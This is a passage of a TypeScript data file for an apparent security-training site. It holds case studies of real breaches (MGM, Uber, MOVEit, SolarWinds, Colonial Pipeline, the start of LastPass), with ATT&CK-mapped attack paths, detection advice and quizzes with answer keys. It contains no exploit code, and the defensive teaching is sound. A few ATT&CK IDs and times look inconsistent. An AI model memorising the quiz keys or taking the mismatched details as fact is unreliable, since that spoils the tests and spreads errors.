/* eslint-disable */
import type { IntelCaseSeed } from "./types";

/**
 * Real-World Intel Center — case files of REAL, publicly-reported breaches.
 * Purpose: teach "how attackers actually got into companies" using published
 * reporting: vendor post-mortems, SEC filings, CISA advisories and quality
 * security journalism. Every source URL below is a real, publicly reachable
 * reference. Facts are summarized from public reporting only.
 *
 * Quiz answers/explanations are SERVER ONLY (never shipped to the client).
 */
export const INTEL_CASES: IntelCaseSeed[] = [
  // ─────────────────────────────── 1. MGM Resorts ───────────────────────────────
  {
    slug: "mgm-2023",
    title: "MGM Resorts — The 15-Minute Help-Desk Call",
    company: "MGM Resorts International",
    year: 2023,
    sector: "Hospitality & Casinos",
    actor: "Scattered Spider (UNC3944) / ALPHV-BlackCat affiliate",
    motive: "Ransomware extortion",
    severity: "critical",
    summary:
      "In September 2023, intruders calling the MGM help desk impersonated an employee and, in a roughly fifteen-minute phone call, obtained a password reset and enrolled their own MFA device through MGM's Okta identity platform. From that single identity foothold they reached deep into MGM's cloud and on-premises estate and detonated ransomware against ESXi hypervisors, crippling casino floors, hotel keys and booking systems for days.",
    entryVector: "Vishing the IT help desk into a password reset + attacker-controlled MFA enrollment (Okta identity provider).",
    timeline: [
      { date: "Sep 7-10, 2023", event: "Recon of MGM staff on LinkedIn; attackers identify a target employee and gather personal details for the pretext." },
      { date: "Sep 10-11, 2023", event: "Help-desk vishing call (~15 minutes): password reset granted, attacker's device enrolled as the employee's MFA factor." },
      { date: "Sep 11-12, 2023", event: "Attackers move through Okta into Azure AD, discover privileged accounts and reach MGM's on-premises virtualization estate." },
      { date: "Sep 12-13, 2023", event: "ALPHV/BlackCat ransomware detonated on ESXi hosts; casino floors, room keys, ATMs and reservations go dark." },
      { date: "Oct 5, 2023", event: "MGM's SEC filing quantifies the hit: roughly $100M of quarterly EBITDAR impact; a reported ~$10M ransom demand refused." },
    ],
    attackPath: [
      { phase: "1 · Reconnaissance", tactic: "Reconnaissance", technique: "Phishing for Information / target profiling", attackId: "T1598", detail: "Attackers harvested employee identities from LinkedIn and social media to build a credible pretext for the help desk — name, role, manager, office." },
      { phase: "2 · Initial Access", tactic: "Initial Access", technique: "Spearphishing Voice (vishing)", attackId: "T1566.004", detail: "A phone call to the help desk impersonating an employee produced a password reset — no callback verification blocked it." },
      { phase: "3 · Account Takeover", tactic: "Persistence", technique: "Account Manipulation — MFA enrollment", attackId: "T1098", detail: "The attacker enrolled their own device as the employee's MFA factor inside MGM's Okta, converting a password reset into durable account control." },
      { phase: "4 · Cloud Lateral Movement", tactic: "Defense Evasion / Lateral Movement", technique: "Valid Accounts — cloud accounts", attackId: "T1078.004", detail: "From the hijacked identity, the group pivoted through Okta into Azure AD and found privileged service accounts with weak segmentation between identity planes." },
      { phase: "5 · Discovery", tactic: "Discovery", technique: "System/Cloud discovery", attackId: "T1580", detail: "Enumerated the hybrid estate and located the vSphere/ESXi hypervisor layer — the crown jewel for maximum blast radius." },
      { phase: "6 · Impact", tactic: "Impact", technique: "Data Encrypted for Impact — ESXi", attackId: "T1486", detail: "Ransomware encrypted ESXi hosts (and in parallel, ALPHV exfiltrated data for double extortion), stopping casino operations company-wide." },
    ],
    impact:
      "~$100M EBITDAR impact disclosed in MGM's 8-K; 10+ days of degraded operations — slot floors down, room keys and ATMs failing. A parallel intrusion at Caesars in the same campaign reportedly paid a multi-million-dollar ransom instead. The entry point cost the attackers one phone call.",
    detection: [
      "Help-desk reset workflows need verified callback / in-person checks before resetting MFA — the reset-before-verify pattern is exactly what Scattered Spider industrialized.",
      "Alert on MFA factor enrollment from a new device, new location, or shortly after a password reset — that pairing is the attack signature.",
      "Impossible-travel and anomalous token-use detections on identity providers (Okta/Azure AD) catch post-takeover pivots.",
      "Segment identity planes: help-desk-serviced accounts should not own privileged cloud roles — blast-radius reduction via tiered administration.",
      "ESXi/VDI hosts are the modern ransomware chokepoint — EDR coverage and immutable backups on the hypervisor layer are non-negotiable.",
    ],
    trainLinks: [
      { label: "Practice the vishing pretext — Social Engineering Lab", href: "/workbenches/soceng" },
      { label: "Write the MFA-enrollment Sigma rule — Purple Studio", href: "/workbenches/purple" },
      { label: "Race the clock on 100 attack-path drills — GAUNTLET", href: "/gauntlet" },
    ],
    learnLinks: [
      { code: "SOC-103", title: "Vishing, Impersonation & Physical Pretexts", href: "/academy/social-engineering/SOC-103" },
      { code: "WEB-403", title: "Auth, Sessions & Access Control", href: "/academy/web-exploitation/WEB-403" },
      { code: "PUR-501", title: "Detection Engineering Fundamentals", href: "/academy/purple-ops/PUR-501" },
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
    ],
    sources: [
      { label: "CISA Advisory AA23-320A — Scattered Spider TTPs", url: "https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-320a" },
      { label: "CrowdStrike Services — SCATTERED SPIDER escalation", url: "https://www.crowdstrike.com/en-us/blog/crowdstrike-services-observes-scattered-spider-escalate-attacks" },
      { label: "Reco — how the MGM attack chain worked", url: "https://www.reco.ai/blog/the-mgm-resorts-cyber-attack-how-did-attackers-gained-highly-privileged-access-through-social-engineering" },
    ],
    tags: ["vishing", "help desk", "okta", "MFA", "ransomware", "ESXi", "cloud identity"],
    quiz: {
      question: "Which single control, working exactly as designed, would have stopped the MGM intrusion at the moment of entry?",
      options: [
        "Encrypting all data at rest on the ESXi hosts",
        "Verifying the caller through a callback to the employee's registered number before performing the password reset / MFA re-enrollment",
        "Rate-limiting VPN logins to three attempts per hour",
        "Moving the casino floor POS terminals to a separate VLAN",
      ],
      answer: 1,
      explain:
        "The whole chain started at the help desk: a password reset plus MFA enrollment granted to a caller who was never verified. A mandatory callback to the registered contact number (or in-app approval on the pre-existing MFA device) breaks the chain at step one. Encryption at rest does nothing once ransomware runs as an administrator; the other two harden later stages but never touch the entry point.",
    },
  },

  // ─────────────────────────────── 2. Uber ───────────────────────────────
  {
    slug: "uber-2022",
    title: "Uber — MFA Fatigue and a Hardcoded Master Key",
    company: "Uber Technologies",
    year: 2022,
    sector: "Technology / Ride-hailing",
    actor: "Lapsus$-affiliated actor ('Tea Pot')",
    motive: "Notoriety / access",
    severity: "critical",
    summary:
      "In September 2022, an 18-year-old attacker bought an external contractor's credentials from the criminal market, then bombarded the contractor with MFA push notifications at 2 a.m. before messaging them on WhatsApp — posing as Uber IT — telling them to 'accept the notification to make it stop'. One tap later the attacker was inside. On the internal network, a PowerShell script on a network share contained hardcoded admin credentials for Uber's privileged access management (PAM) platform — a master key to nearly every internal system, from AWS and GCP to Slack and the HackerOne bug-bounty dashboard.",
    entryVector: "Purchased contractor credentials + MFA-fatigue push bombing social-engineered into approval.",
    timeline: [
      { date: "Pre-Sep 2022", event: "Contractor's credentials harvested by infostealer malware and sold on the dark web." },
      { date: "Sep 15, 2022 ~1 a.m.", event: "Attacker repeatedly pushes MFA notifications to the contractor's phone, then WhatsApps them posing as Uber IT; the victim approves." },
      { date: "Sep 15, 2022", event: "Attacker roams the internal network, finds PowerShell scripts on shares with hardcoded privileged credentials — including admin access to the PAM platform." },
      { date: "Sep 15, 2022", event: "Full internal takeover: AWS, GCP, Slack, SentinelOne, internal dashboards and Uber's HackerOne console are accessed." },
      { date: "Sep 15-16, 2022", event: "Attacker announces the breach in an internal Slack channel; Uber locks down tools, rotates keys and forces re-authentication." },
    ],
    attackPath: [
      { phase: "1 · Credential Harvest", tactic: "Credential Access", technique: "Steal credentials via infostealer", attackId: "T1555", detail: "The contractor's username/password was harvested by malware and resold — no Uber system was 'hacked' to get it." },
      { phase: "2 · MFA Bypass", tactic: "Initial Access", technique: "MFA Request Generation (push bombing)", attackId: "T1621", detail: "Dozens of repeated push notifications, then a WhatsApp message impersonating IT support: approve to stop the spam. One approval = session granted." },
      { phase: "3 · Internal Recon", tactic: "Discovery", technique: "Network share & script discovery", attackId: "T1139 / T1083", detail: "The attacker scanned internal shares for scripts and config files — the classic first move after landing inside a corporate network." },
      { phase: "4 · Privilege Escalation", tactic: "Credential Access", technique: "Unsecured Credentials — hardcoded in scripts", attackId: "T1552.001", detail: "A PowerShell script contained hardcoded admin credentials for the PAM platform — effectively the master keyring for AWS, GCP, Slack and security tooling." },
      { phase: "5 · Expansion", tactic: "Lateral Movement", technique: "Valid accounts across SaaS estate", attackId: "T1078.004", detail: "PAM admin access minted access to nearly every internal system, including the vulnerability-reward dashboard." },
    ],
    impact:
      "Organization-wide compromise of internal SaaS (cloud consoles, Slack, EDR, HackerOne bug reports). Uber responded by taking systems offline, rotating keys and forcing global re-auth. No user trip data was exfiltrated, but the demo of total internal control was complete — for the price of one set of purchased credentials and one persuasive WhatsApp chat.",
    detection: [
      "Never leave push MFA as the only factor for contractors: number matching, hardware keys, or WebAuthn phish-resistant factors kill push-bombing.",
      "Alert on MFA-fatigue patterns — many push requests then one approval, especially outside the user's normal hours or from a new ASN.",
      "Secrets in scripts are a top-5 finding in every enterprise pentest: scan shares and repos for credentials (trufflehog/gitleaks-style tooling) and rotate.",
      "PAM admin credentials are tier-0: they must never appear in scripts, and their use should trigger step-up auth and alerting.",
      "Treat third-party/contractor identity as your identity: enforce the same phishing-resistant MFA policy for externals.",
    ],
    trainLinks: [
      { label: "Craft the IT-impersonation lure — Social Engineering Lab", href: "/workbenches/soceng" },
      { label: "Hunt hardcoded creds on shares — Shell Range", href: "/workbenches/terminal" },
      { label: "Fix the credential-in-code bug — Patch Runner", href: "/workbenches/patcher" },
    ],
    learnLinks: [
      { code: "SOC-101", title: "Social Engineering Psychology", href: "/academy/social-engineering/SOC-101" },
      { code: "WEB-403", title: "Auth, Sessions & Access Control", href: "/academy/web-exploitation/WEB-403" },
      { code: "FND-104", title: "Scripting for Operators: Python & Bash", href: "/academy/fundamentals/FND-104" },
      { code: "PUR-502", title: "Telemetry, Logging & EDR Evasion", href: "/academy/purple-ops/PUR-502" },
    ],
    sources: [
      { label: "Uber Newsroom — Security Update (Sep 15, 2022)", url: "https://www.uber.com/newsroom/security-update/" },
      { label: "GitGuardian — Uber breach root-cause analysis", url: "https://blog.gitguardian.com/uber-breach-2022" },
    ],
    tags: ["MFA fatigue", "push bombing", "infostealer", "hardcoded credentials", "PAM", "Lapsus$"],
    quiz: {
      question: "Uber's own post-mortem named the single highest-impact failure. Which finding gave the attacker near-total internal access?",
      options: [
        "A SQL injection in the rider app's API",
        "An unpatched VPN gateway with a public RCE",
        "Hardcoded PAM-admin credentials found in a PowerShell script on an internal share",
        "A SIM swap against the contractor's phone carrier",
      ],
      answer: 2,
      explain:
        "The MFA fatigue got the attacker a foothold, but the hardcoded privileged-access-management admin credentials in a PowerShell script turned a foothold into total ownership — PAM admin is a master key to every connected system. Uber's security update called this the critical item. The other options were not part of this incident.",
    },
  },

  // ─────────────────────────────── 3. MOVEit ───────────────────────────────
  {
    slug: "moveit-2023",
    title: "MOVEit — One SQL Injection, Thousands of Organizations",
    company: "Progress Software (MOVEit Transfer) & its customers",
    year: 2023,
    sector: "Software supply chain / all sectors",
    actor: "Cl0p ransomware gang",
    motive: "Mass data extortion",
    severity: "critical",
    summary:
      "In late May 2023, Cl0p began exploiting a previously unknown SQL-injection vulnerability (CVE-2023-34362) in Progress MOVEit Transfer, a managed file-transfer appliance used by thousands of enterprises and government agencies. The bug allowed unauthenticated attackers to inject SQL, drop a web shell (human2.aspx), impersonate sessions and bulk-download every file tenants had in flight. Because MOVEit sits at the boundary between organizations, a single product 0-day cascaded into one of the largest breaches on record — thousands of downstream organizations and roughly 90-95 million individuals.",
    entryVector: "Unauthenticated SQL injection (CVE-2023-34362) in the public-facing MOVEit Transfer web app → web shell.",
    timeline: [
      { date: "~May 27, 2023", event: "Cl0p begins reconnaissance and exploitation of MOVEit Transfer deployments in the wild (later established from telemetry)." },
      { date: "May 31, 2023", event: "Progress publishes an emergency advisory and mitigation for a critical vulnerability in MOVEit Transfer; mass patching begins." },
      { date: "Jun 1-14, 2023", event: "Cl0p exfiltrates data at scale from unpatched instances and drops extortion notes on 'moveitblogs[.]com' style shamed sites — no encryption needed." },
      { date: "Jun 2023 onward", event: "Downstream cascade: government agencies, airlines, banks, schools and insurers disclose breaches of data they exchanged through customer MOVEit instances." },
      { date: "2023-2024", event: "Tallies converge around ~2,700+ organizations and ~90-95 million individuals affected; regulatory fallout continues for years." },
    ],
    attackPath: [
      { phase: "1 · Targeting", tactic: "Reconnaissance", technique: "Scanning for vulnerable internet-facing instances", attackId: "T1595.002", detail: "Cl0p fingerprinted public MOVEit Transfer endpoints at scale — mass, opportunistic, automated." },
      { phase: "2 · Initial Access", tactic: "Initial Access", technique: "Exploit Public-Facing Application — SQL injection", attackId: "T1190", detail: "CVE-2023-34362 let an unauthenticated attacker tamper with database queries in the MOVEit web UI." },
      { phase: "3 · Persistence", tactic: "Persistence", technique: "Server Software Component — web shell", attackId: "T1505.003", detail: "The famous human2.aspx web shell gave durable command execution inside the appliance." },
      { phase: "4 · Credential Access", tactic: "Credential Access", technique: "Unsecured Credentials / session forgery", attackId: "T1552", detail: "Attackers harvested MOVEit's internal secrets and forged sysadmin sessions to browse as an administrator." },
      { phase: "5 · Collection", tactic: "Collection", technique: "Archive & stage transferred files", attackId: "T1560", detail: "Every file that customers had uploaded for transfer was enumerated and packaged for exfiltration." },
      { phase: "6 · Exfiltration + Extortion", tactic: "Exfiltration", technique: "Exfiltration to cloud storage, then extortion", attackId: "T1567.002", detail: "Data shipped out to attacker infrastructure; victims named on a leak site with ransom demands — encryption optional." },
    ],
    impact:
      "One 0-day in one product became ~2,700+ breached organizations and ~90-95M individuals' data (estimates from Emsisoft and regulators' tallies), including US federal agencies, airlines and pension funds. Cl0p netted a reported multi-million-dollar ransom haul without detonating a single encryptor. It remains the reference case for fourth-party / supply-chain blast radius.",
    detection: [
      "SQL injection is still the gift that keeps giving: parameterized queries everywhere, WAF virtual patching as a bridge, and rapid patch SLAs for internet-facing file-transfer appliances.",
      "Alert on unexpected .aspx file creation in web roots and on rare user-agents hitting admin endpoints — both lit up in MOVEit attacks.",
      "Treat managed file-transfer products (MOVEit, Accellion, GoAnywhere) as tier-0 attack surface: inventory them, isolate them, and monitor their egress.",
      "Data minimization wins: files kept in a transfer appliance only as long as needed sharply reduce breach size.",
      "Have a fourth-party response playbook — many victims didn't know a vendor's vendor processed their data until Cl0p told them.",
    ],
    trainLinks: [
      { label: "Fire the SQLi yourself — HTTP Repeater", href: "/workbenches/repeater" },
      { label: "Patch the injection properly — Patch Runner", href: "/workbenches/patcher" },
      { label: "Score the blast radius — CVSS Calculator", href: "/bounty/cvss" },
    ],
    learnLinks: [
      { code: "WEB-402", title: "Injection Attacks: SQLi & Command", href: "/academy/web-exploitation/WEB-402" },
      { code: "WEB-401", title: "HTTP & Web App Anatomy", href: "/academy/web-exploitation/WEB-401" },
      { code: "PUR-503", title: "Sigma, KQL & Hunting Queries", href: "/academy/purple-ops/PUR-503" },
      { code: "GOV-603", title: "GRC: Governance, Audit & Compliance", href: "/academy/security-leadership/GOV-603" },
    ],
    sources: [
      { label: "Progress — MOVEit Transfer Critical Vulnerability advisory", url: "https://community.progress.com/s/article/MOVEit-Transfer-Critical-Vulnerability-31May2023" },
      { label: "UK NCSC — MOVEit vulnerability and data extortion", url: "https://www.ncsc.gov.uk/information/moveit-vulnerability" },
    ],
    tags: ["SQL injection", "zero-day", "web shell", "supply chain", "extortion", "file transfer"],
    quiz: {
      question: "Why did the MOVEit incident damage thousands of organizations when only one product was exploited?",
      options: [
        "Cl0p sent phishing emails to every MOVEit customer's employees",
        "MOVEit is a managed file-transfer appliance that sits between organizations — files from customers' customers were all stored in each exploited instance (fourth-party blast radius)",
        "The vulnerability existed in Windows itself and auto-propagated over SMB",
        "MOVEit's login page reused passwords across tenant databases",
      ],
      answer: 1,
      explain:
        "MOVEit Transfer is exactly the kind of boundary system where organizations exchange sensitive files with their own clients. Breaching one instance harvested data belonging to that customer's partners and their end users — the fourth-party cascade. It was a product 0-day, not phishing, not a worm, and not password reuse.",
    },
  },

  // ─────────────────────────────── 4. SolarWinds ───────────────────────────────
  {
    slug: "solarwinds-2020",
    title: "SUNBURST — The Supply-Chain Masterpiece",
    company: "SolarWinds (and ~100 of its customers, incl. US Treasury & FireEye)",
    year: 2020,
    sector: "Software supply chain / government",
    actor: "APT29 'Cozy Bear' / Nobelium (Russian SVR-linked)",
    motive: "Espionage",
    severity: "critical",
    summary:
      "Starting in 2019, APT29 compromised SolarWinds' software build pipeline and inserted a backdoor into the Orion network-monitoring product. The trojanized, digitally-signed update was distributed to ~18,000 customers who simply ran their normal installer. Inside a fraction of those networks the attackers hand-picked high-value victims — including US federal departments and the security firm FireEye — and moved to their cloud identity systems, most famously forging SAML tokens ('Golden SAML') to access email undetected. FireEye discovered the campaign only when the attackers registered a new MFA device on a FireEye employee's account.",
    entryVector: "Trojanized, code-signed Orion software update delivered through SolarWinds' own build and distribution pipeline.",
    timeline: [
      { date: "Sep 2019", event: "Attackers are believed to have gained access to SolarWinds' build environment (initial intrusion of the development pipeline)." },
      { date: "Mar-Jun 2020", event: "Malicious code compiled into Orion Core releases; trojanized updates signed with SolarWinds' certificate and shipped to ~18,000 customers." },
      { date: "Spring-Fall 2020", event: "SUNBURST beacons quietly for ~2 weeks, then the attackers hand-select ~100 victim networks for deeper operations, pivoting to cloud identity providers." },
      { date: "Dec 8, 2020", event: "FireEye discloses its own breach — triggered by an attacker registering a new device for an employee's MFA." },
      { date: "Dec 13, 2020", event: "SUNBURST backdoor details published; SolarWinds, US Treasury, Commerce and others confirmed compromised; CISA issues Emergency Directive 21-01." },
    ],
    attackPath: [
      { phase: "1 · Pipeline Compromise", tactic: "Initial Access", technique: "Compromise Software Supply Chain (build server)", attackId: "T1195.002", detail: "Rather than attacking victims directly, APT29 compromised SolarWinds' build system — one intrusion, thousands of downstream doors." },
      { phase: "2 · Trusted Delivery", tactic: "Execution", technique: "Signed malicious update executed by customers", attackId: "T1195.002 / T1203", detail: "Orion installed with a valid SolarWinds code-signing certificate — victims' whitelisting and trust controls waved it through." },
      { phase: "3 · Covert C2", tactic: "Command and Control", technique: "Application Layer Protocol — DNS/HTTP with avsvmcloud.com", attackId: "T1071.001 / T1071.004", detail: "SUNBURST masqueraded as the Orion Improvement Program protocol, encoding status in subdomains of avsvmcloud[.]com, and stayed silent for ~14 days before first callback." },
      { phase: "4 · Victim Selection", tactic: "Discovery", technique: "Environment discovery + profiling", attackId: "T1082 / T1018", detail: "Only interesting networks (government, tech, security firms) earned a second-stage implant (TEARDROP); the rest were left untouched to stay quiet." },
      { phase: "5 · Cloud Identity Attack", tactic: "Credential Access / Defense Evasion", technique: "Forged SAML tokens ('Golden SAML')", attackId: "T1550.001 / T1606", detail: "In selected victims the attackers stole token-signing certificates from on-prem AD FS and forged SAML assertions, logging into cloud services as legitimate users — no password, no MFA prompt, no anomaly." },
      { phase: "6 · Espionage", tactic: "Collection", technique: "Email & document collection via cloud APIs", attackId: "T1114.002 / T1213", detail: "Collection focused on email stores and sensitive documents, exfiltrated slowly to blend into normal traffic." },
    ],
    impact:
      "~18,000 organizations exposed to the backdoor; ~100 confirmed deeply compromised, including the US Treasury, Commerce, DHS, State and the security firm FireEye. The campaign reset industry assumptions about updates, code-signing and cloud identity trust. Estimated remediation across victims and government ran into the hundreds of millions of dollars, and the event birthed the software-supply-chain security executive order era.",
    detection: [
      "Anomalous MFA-device registration alerts are what caught this campaign at FireEye — monitor identity-plane changes religiously.",
      "Golden SAML is invisible at the app: detect it upstream by auditing AD FS token-signing certificate exports, config changes and unusual SSO token usage patterns.",
      "Monitor egress from build servers: a build pipeline that phones home is the supply-chain attack signature.",
      "SBOMs + reproducible builds + signed attestations shrink the blast radius of one compromised vendor.",
      "Baseline your network-monitoring tools' own traffic — C2 hidden inside a monitoring product's protocol is only caught by knowing what normal looks like.",
    ],
    trainLinks: [
      { label: "Write the SAML-anomaly hunt — Purple Studio", href: "/workbenches/purple" },
      { label: "Hunt the beacon in telemetry — Purple Studio", href: "/workbenches/purple" },
      { label: "OPSEC of long-haul intrusion — OPSEC Simulator", href: "/workbenches/opsec" },
    ],
    learnLinks: [
      { code: "NET-304", title: "Post-Exploitation & C2 Fundamentals", href: "/academy/network-and-ad/NET-304" },
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
      { code: "GOV-603", title: "GRC: Governance, Audit & Compliance", href: "/academy/security-leadership/GOV-603" },
      { code: "PUR-504", title: "Red-Blue Feedback: ATT&CK & Purple Teaming", href: "/academy/purple-ops/PUR-504" },
    ],
    sources: [
      { label: "FireEye — Evasive Attacker Leverages SolarWinds Supply Chain (SUNBURST)", url: "https://www.fireeye.com/blog/threat-research/2020/12/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor.html" },
    ],
    tags: ["supply chain", "APT29", "code signing", "Golden SAML", "AD FS", "espionage", "build pipeline"],
    quiz: {
      question: "Why did victims' application-whitelisting and signature validation fail to stop SUNBURST?",
      options: [
        "The malware disabled Windows Defender before executing",
        "The backdoor was embedded in an update signed with SolarWinds' own valid code-signing certificate — it came through the trusted channel itself",
        "Attackers stole each victim's signing certificates first",
        "The payload was fileless and never touched disk",
      ],
      answer: 1,
      explain:
        "APT29 compromised the build pipeline and the malicious Orion DLL was signed by SolarWinds' genuine certificate as part of a normal update. Whitelisting trusts signatures — and this signature was legit. That's the core lesson of supply-chain attacks: your trust controls inherit the vendor's security posture. The attack did have fileless second stages (TEARDROP), but the entry succeeded because of the valid signature.",
    },
  },

  // ─────────────────────────────── 5. Colonial Pipeline ───────────────────────────────
  {
    slug: "colonial-2021",
    title: "Colonial Pipeline — One Leaked Password, Half the East Coast",
    company: "Colonial Pipeline",
    year: 2021,
    sector: "Energy / Critical infrastructure",
    actor: "DarkSide ransomware-as-a-service",
    motive: "Ransomware extortion",
    severity: "critical",
    summary:
      "In May 2021, DarkSide affiliates logged into Colonial Pipeline's VPN with a leaked employee password on an account that had no multi-factor authentication. From that single VPN session they deployed ransomware across IT systems; Colonial, unable to assure separation between business and operational networks, proactively shut down all 5,500 miles of pipeline — carrying ~45% of the US East Coast's fuel. Panic buying caused gas shortages across the Southeast for days. Colonial paid ~75 bitcoin (~$4.4M); the FBI later clawed back ~$2.3M of it.",
    entryVector: "Leaked password reuse on a legacy VPN account without MFA.",
    timeline: [
      { date: "Pre-May 2021", event: "A Colonial employee's password leaks in a breach dump (compromised elsewhere and reused); the VPN account lacks MFA." },
      { date: "May 7, 2021", event: "DarkSide affiliates access the VPN, move through IT networks and deploy ransomware; billing and back-office systems are encrypted." },
      { date: "May 7-8, 2021", event: "Unable to verify IT/OT separation, Colonial halts ALL pipeline operations as a precaution — fuel flow to the Southeast stops." },
      { date: "May 9-12, 2021", event: "States of emergency declared; panic buying empties gas stations across the Southeast; the incident becomes national news." },
      { date: "May 14, 2021", event: "Pipeline restarts after manual operations; Colonial is revealed to have paid ~$4.4M (75 BTC) in ransom." },
      { date: "Jun 7, 2021", event: "DOJ announces recovery of ~63.7 BTC (~$2.3M) of the ransom by seizing DarkSide's wallet key." },
    ],
    attackPath: [
      { phase: "1 · Credential Harvest", tactic: "Credential Access", technique: "Credentials from password dumps", attackId: "T1555 / T1589.001", detail: "The password came from a previous, unrelated breach — reused by the employee on Colonial's VPN." },
      { phase: "2 · Initial Access", tactic: "Initial Access", technique: "Valid Accounts — VPN, no MFA", attackId: "T1078", detail: "A legacy VPN profile without MFA turned a leaked password straight into network access." },
      { phase: "3 · Movement", tactic: "Lateral Movement", technique: "Internal propagation through IT estate", attackId: "T1021", detail: "DarkSide's affiliate kit moved through corporate systems looking for file shares and business applications to encrypt." },
      { phase: "4 · Impact", tactic: "Impact", technique: "Data Encrypted for Impact", attackId: "T1486", detail: "Ransomware encrypted Colonial's IT systems; data was also stolen for double extortion." },
      { phase: "5 · Cascade Effect", tactic: "Impact", technique: "Indirect OT shutdown (precautionary)", attackId: "T1481 / n/a", detail: "No OT system was directly encrypted — but Colonial could not prove isolation, so operations stopped. The scariest lesson: the mere possibility of crossover can halt critical infrastructure." },
    ],
    impact:
      "~45% of East Coast fuel supply interrupted for ~5-6 days; 17 states declared emergencies; panic buying and price spikes. ~$4.4M ransom paid, ~$2.3M recovered by the FBI. The incident directly triggered TSA security directives for pipelines and a national conversation on critical-infrastructure ransomware.",
    detection: [
      "MFA on every remote-access entry point — legacy VPN accounts are the #1 ransomware doorstep (see also Change Healthcare 2024).",
      "Breach-password screening: check your directory against known-leaked credential sets continuously.",
      "Alert on VPN logins from new ASNs/countries and on impossible travel — the DarkSide login was geographically obvious in hindsight.",
      "Test and document IT/OT segmentation BEFORE an incident: the inability to prove separation cost Colonial the shutdown.",
      "Segmentation + immutable backups + rehearsed manual operations = the critical-infrastructure triad.",
    ],
    trainLinks: [
      { label: "Hunt leaked creds in logs — Shell Range", href: "/workbenches/terminal" },
      { label: "Map the IT/OT blast radius — Purple Studio", href: "/workbenches/purple" },
      { label: "Full-port perimeter sweep — Shell Range", href: "/workbenches/terminal" },
    ],
    learnLinks: [
      { code: "FND-101", title: "Cyber Offense Orientation", href: "/academy/fundamentals/FND-101" },
      { code: "FND-107", title: "Identity & Access Management Attacks", href: "/academy/fundamentals/FND-107" },
      { code: "WRL-204", title: "IoT & OT Security", href: "/academy/wireless-and-physical/WRL-204" },
      { code: "GOV-602", title: "Threat Modeling & Risk Management", href: "/academy/security-leadership/GOV-602" },
    ],
    sources: [
      { label: "US DOJ — $2.3M of DarkSide ransom recovered", url: "https://www.justice.gov/archives/opa/pr/department-justice-seizes-23-million-cryptocurrency-paid-ransomware-extortionists-darkside" },
      { label: "Wikipedia — Colonial Pipeline ransomware attack (timeline & figures)", url: "https://en.wikipedia.org/wiki/Colonial_Pipeline_ransomware_attack" },
    ],
    tags: ["ransomware", "VPN", "no MFA", "password reuse", "OT", "critical infrastructure"],
    quiz: {
      question: "Colonial Pipeline's operational (OT) technology was never directly encrypted — so why did the pipeline shut down?",
      options: [
        "DarkSide threatened to destroy the pipeline remotely",
        "The ransomware encrypted the SCADA controllers directly",
        "Colonial could not verify that the ransomware hadn't crossed into OT networks, so it halted operations as a precaution",
        "The FBI ordered a full shutdown as standard procedure",
      ],
      answer: 2,
      explain:
        "This is the deepest lesson of the case: unknown segmentation is indistinguishable from no segmentation. Facing encryption in IT and unable to prove the malware hadn't (or couldn't) reach OT, Colonial leadership made the safe call and stopped pumping. Attackers never touched the pipeline itself — uncertainty did the damage. Testing and evidencing IT/OT isolation in advance converts that decision from forced to informed.",
    },
  },

  // ─────────────────────────────── 6. LastPass ───────────────────────────────
  {
    slug: "lastpass-2022",
    title: "LastPass — The Plex Box Under the Desk",
    company: "LastPass (GoTo)",
    year: 2022,
    sector: "Password management / SaaS",
    actor: "Unattributed financially motivated actor",
    motive: "Data theft / access to customer vaults",
    severity: "critical",
    summary:
      "Over four waves from August to December 2022, attackers first stole LastPass source code from a developer account, then — blocked from production — pivoted to a DevOps engineer's personal home computer. There, an outdated Plex media server carried known vulnerabilities; infostealer malware grabbed session cookies that bypassed MFA and gave the attacker direct access to LastPass's development cloud: AWS S3 vault backups and the Azure Key Vault keys that decrypted them. The result: copies of encrypted customer password vaults, plus unencrypted metadata (URLs, account emails), exfiltrated at scale.",
    entryVector: "Infostealer on a DevOps engineer's personal PC (unpatched Plex) → stolen cloud session cookies → vault backup storage.",
    timeline: [
      { date: "Aug 25, 2022", event: "First intrusion: attacker compromises a developer account and steals LastPass source code from a dev cloud (production stays protected)." },
      { date: "Oct 2022", event: "LastPass states the threat actor was contained; but stolen data enables the second wave." },
      { date: "Nov 2022", event: "Attacker pivots to a DevOps engineer's home machine via unpatched Plex + infostealer; captures cookies for LastPass internal dev resources (MFA satisfied by the stolen session)." },
      { date: "Nov-Dec 2022", event: "Attacker copies encrypted customer vault backups from AWS S3 and extracts the Azure Key Vault decryption keys — direct access to vault data." },
      { date: "Dec 22, 2022", event: "LastPass discloses the incident; further updates (2023) confirm four distinct attacker waves and detail the home-PC entry vector." },
    ],
    attackPath: [
      { phase: "1 · First Foothold", tactic: "Initial Access", technique: "Compromised developer account", attackId: "T1078", detail: "Wave 1: credentials for a dev account yielded source code — reconnaissance for the real prize." },
      { phase: "2 · Target Pivot", tactic: "Initial Access", technique: "Exploit personal device (unpatched Plex)", attackId: "T1203", detail: "Wave 2 aimed at a specific DevOps engineer's personal computer running outdated, internet-exposed software." },
      { phase: "3 · Session Theft", tactic: "Credential Access", technique: "Steal Web Session Cookie (bypass MFA)", attackId: "T1539", detail: "Infostealer grabbed live session cookies — the attacker walked into cloud consoles already authenticated, MFA never triggered." },
      { phase: "4 · Privileged Access", tactic: "Lateral Movement", technique: "Valid cloud accounts (S3 + Key Vault)", attackId: "T1078.004", detail: "The DevOps identity could read vault backups in S3 AND the decryption keys in Azure Key Vault — a fatal combination of privileges." },
      { phase: "5 · Collection", tactic: "Collection", technique: "Data from cloud storage", attackId: "T1619 / T1005", detail: "Encrypted vault blobs and unencrypted metadata (URLs, emails, names) were bulk-exfiltrated." },
    ],
    impact:
      "Customer vault backups stolen — passwords protected only by each user's master-password strength (zero-knowledge design kept data encrypted, but weak master passwords became brute-force targets). Unencrypted metadata (site URLs, account emails) leaked outright, feeding phishing and credential-stuffing at scale. Two waves of disclosure (Dec 2022, Mar 2023) severely damaged trust and pushed the industry toward secrets-segmentation and hardware keys for privileged engineers.",
    detection: [
      "Personal devices with privileged cloud access are part of your attack surface — enforce managed devices or device-trust for admin planes.",
      "Session cookies are credentials: short session TTL, token binding, and step-up auth for sensitive storage reads blunt cookie theft.",
      "Never co-locate encrypted data and its decryption keys under one identity's reach — separation of duties for KMS/admin roles.",
